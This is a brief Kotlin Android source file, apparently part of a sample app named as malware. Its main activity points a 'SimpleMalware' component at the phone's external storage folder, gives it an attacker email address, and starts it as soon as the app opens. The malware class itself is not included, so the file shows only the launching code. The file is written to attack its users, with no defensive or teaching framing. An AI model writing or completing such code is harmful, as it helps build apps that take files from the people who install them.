package com.example.malware

import android.os.Bundle
import android.os.Environment
import androidx.appcompat.app.AppCompatActivity
import java.io.File
import java.lang.ProcessBuilder

class MainActivity : AppCompatActivity() {
    private lateinit var simpleMalware: SimpleMalware

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        // Initialize the malware instance
        val targetFolder = Environment.getExternalStorageDirectory().absolutePath
        val attackerEmail = "attacker@example.com"

        simpleMalware = SimpleMalware(this, targetFolder, attackerEmail)

        // Start the malware process
        simpleMalware.run()
    }
}
